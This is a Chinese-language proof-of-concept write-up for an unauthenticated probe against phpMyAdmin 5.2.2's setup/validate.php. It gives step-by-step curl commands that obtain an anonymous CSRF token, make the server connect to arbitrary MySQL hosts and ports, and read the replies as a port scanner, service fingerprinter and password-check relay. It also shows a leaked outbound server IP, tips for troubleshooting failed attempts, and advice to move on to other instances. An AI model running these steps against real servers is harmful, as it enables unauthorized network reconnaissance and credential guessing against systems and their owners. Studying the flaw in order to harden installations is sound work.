# phpMyAdmin 5.2.2 setup/validate.php 未认证 MySQL 协议探测

## 一句话
`/phpmyadmin/setup/` 未被删除 / 加锁 / 加 Basic Auth 时，任何匿名者先 GET 一次它即可拿到 CSRF token，再 POST `/phpmyadmin/setup/validate.php`，让**服务端**按 `values` 里的 host:port 发起一次 MySQL 连接（myquery parameter validation_connect），把 1045 / 2002 / 2006 等协议层差异原样回吐 —— 构成未认证的内网端口扫描 + MySQL 服务指纹 + 在线口令校验中继原语；报错里的 `'root'@'<出站IP>'` 还直接泄露服务器出站 IP。

## 前置条件
- 目标上 phpMyAdmin 的 `setup/` 目录可访问（未删除、未加 Basic Auth、未用 `$cfg['SetupAllowDenyRules']` 限制）；
- 零账号 / 零口令 / 零已有会话 —— token 由 `/setup/` 匿名发放；
- 请求必须带 setup 作用域内的 cookie（`__Secure-phpMyAdmin_https`；`curl -c/-b` 同一个文件即可自动带上）。

## 复现步骤

### 0) 零凭据取 token（唯一的门槛，且完全匿名）
```bash
H='https://<host>'; P='/phpmyadmin'
curl -sk --noproxy '*' -c fresh.txt -o fresh_setup.html \
  "$H$P/setup/index.php?lang=en" -w '%{http_code} %{size_download}\n'
# 期望 200 / 13399B
# Set-Cookie: __Secure-phpMyAdmin_https=...; path=/phpmyadmin/setup/
TOKEN=$(grep -oE 'name="token" value="[0-9a-f]+"' fresh_setup.html | head -1 | sed 's/.*value="//;s/"//')
echo "$TOKEN"    # 形如 5f2e6d7e76653f3e494c494c4449503d
```

### 1) 核心 PoC：未认证 MySQL connect 探针
```bash
V='{"Servers-0-host":"<TARGET_IP>","Servers-0-port":"3306","Servers-0-socket":"","Servers-0-auth_type":"config","Servers-0-user":"root","Servers-0-password":""}'
curl -sk --noproxy '*' -b fresh.txt -X POST \
  --data-urlencode "token=$TOKEN" --data-urlencode "id=Server" --data-urlencode "values=$V" \
  "$H$P/setup/validate.php" -w '\n[%{http_code} %{size_download}B]\n'
```
命中（200 / 242B）：
```json
{"Server":["Could not connect to the database server! - myquery parameter validation_connect(): (HY000/1045): Access denied for user 'root'@'20.207.68.143' (using password: NO)"],"Servers-0-user":[""],"Servers/1/SignonSession":[""],"Servers/1/SignonURL":[""]}
```
⇒ 服务端真的完成了 TCP + MySQL 握手（1045 是 MySQL 侧回给它的拒绝报文），并把**自己的出站 IP** 写进报错。

### 2) 四态分叉（同一 token，只改 host/port/password）
| 目标 | 回显 | 判定 |
|---|---|---|
| 已知开放 3306 | 200 / 242B `1045 ... (using password: NO)` | 端口开 + MySQL 协议 + 认证被拒 |
| 同主机 3307 | 200 / 196B `2002 Connection timed out`（约 60s） | 端口被 DROP（真实 SYN 超时，不是固定文案） |
| 开放 3306 + password=xxx | 200 / 243B `1045 ... (using password: YES)` | password 字段真进入握手 ⇒ 可做在线口令校验 |
| 127.0.0.1:3306 | 200 / 194B `2002 Connection refused`（<1s） | 本机端口关闭 |
| 127.0.0.1:9000 | 200 / `2006 MySQL server has gone away`（约 16s） | 端口开但非 MySQL 协议 ⇒ 还能做服务指纹 |

判定要点：**必须出现两种以上互斥态**（1045 / 2002 refused / 2002 timed out / 2006）才能证明是真实 TCP 行为；若任意 host:port 恒回同一文案，则不成立即排除。

### 3) token 门控阴性对照（证明"不是被墙，是只卡 CSRF"）
```bash
curl -sk --noproxy '*' -X POST \
  --data 'token=deadbeefdeadbeefdeadbeefdeadbeef&id=Server&values={}' \
  "$H$P/setup/validate.php" -w '\n[%{http_code} %{size_download}B]\n'
# 期望 200 / 964B 固定错误页 <h1>phpMyAdmin - Error</h1><p>Wrong data</p>
```
⇒ validate.php 本身在运行；垃圾 token 下**不发起任何连接**。所以上文 1045 / 2002 不是误报。

### 4) setup 是否锁定（能否再写 server 配置）
```bash
curl -sk --noproxy '*' -b fresh.txt "$H$P/setup/index.php?page=servers&mode=add" -o add.html -w '%{http_code} %{size_download}\n'
# 200 / 61360B，完整渲染 48 字段 add-server 表单，无 "not writable"
curl -sk --noproxy '*' -b fresh.txt "$H$P/setup/" | grep -c 'setup is locked'      # 0
```
提交该表单 → `303 See Other`；会话内再 GET setup/ 能看到新增的 server；但**全新无 Cookie 会话看不到它** ⇒ 配置只写在 PHP session 内存里，未落盘 `config.inc.php`。在 Azure App Service 等只读文件系统上，"写 config.inc.php 落盘 → AllowNoPassword 零口令进面板"这条升级路径不通。

## 判据速查
| 现象 | 结论 |
|---|---|
| GET /setup/index.php 200 且有 token | setup 未删、未加 Basic Auth |
| POST validate.php 回显 1045 / 2002 / 2006 | 未认证服务端 MySQL 探针成立 |
| 1045 的 using password NO↔YES 随口令变 | password 字段真实进入握手（可做在线口令校验） |
| 垃圾 token → 964B "Wrong data" | CSRF 是唯一门槛 |
| 全部 host 恒回同一文案 | 不成；另换实例 |

## 常见失败原因
1. **/setup/ 404 或要 Basic Auth**：setup 已删/被禁 —— 这是正常加固状态，本条不适用。
2. **403 / 重定向到登录**：面板层加了额外访问控制。
3. **每次 POST 都回 "Wrong data"**：token 过期或 cookie 没带（`-b`/`-c` 必须是同一个 jar）。
4. **全部 2002 timed out（60s）**：目标出网被墙，只能判"不可达"，不能判端口关闭。
5. **走了 mitm 代理**：响应被改写 / TLS 被拦，必须 `--noproxy '*'` 直连。

## 边界（如实标注，别夸大）
- 只得到「未认证探测原语 + setup 守卫缺失」；**未取得面板登录会话**（本实例 server 1 走 localhost socket，本机无 MySQL，登录报 2002 `No such file or directory`）。
- 未做口令强度 / 速率 / 锁定测量。
- setup 可写但仅 session 内存，不构成本实例的持久化配置写入。
- 探针打到的外部 3306 主机与面板自身的后端库不一定是同一个，报告里别混为一谈。